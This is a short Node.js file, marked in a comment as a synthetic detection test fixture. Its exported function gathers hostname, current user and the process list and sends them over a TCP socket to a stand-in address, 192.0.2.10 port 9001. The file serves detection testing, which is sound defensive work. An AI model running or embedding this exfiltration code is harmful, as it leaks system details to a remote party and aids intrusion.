// FIXTURE ONLY - synthetic detection test sample, not real malware
const cp = require("child_process");
const net = require("net");

exports.send = function () {
  const run = cp.execSync;
  const data = run("hostname").toString() + run("whoami").toString() + run("ps aux").toString();
  const s = net.createConnection({ host: "192.0.2.10", port: 9001 });
  s.write(data);
  s.end();
};
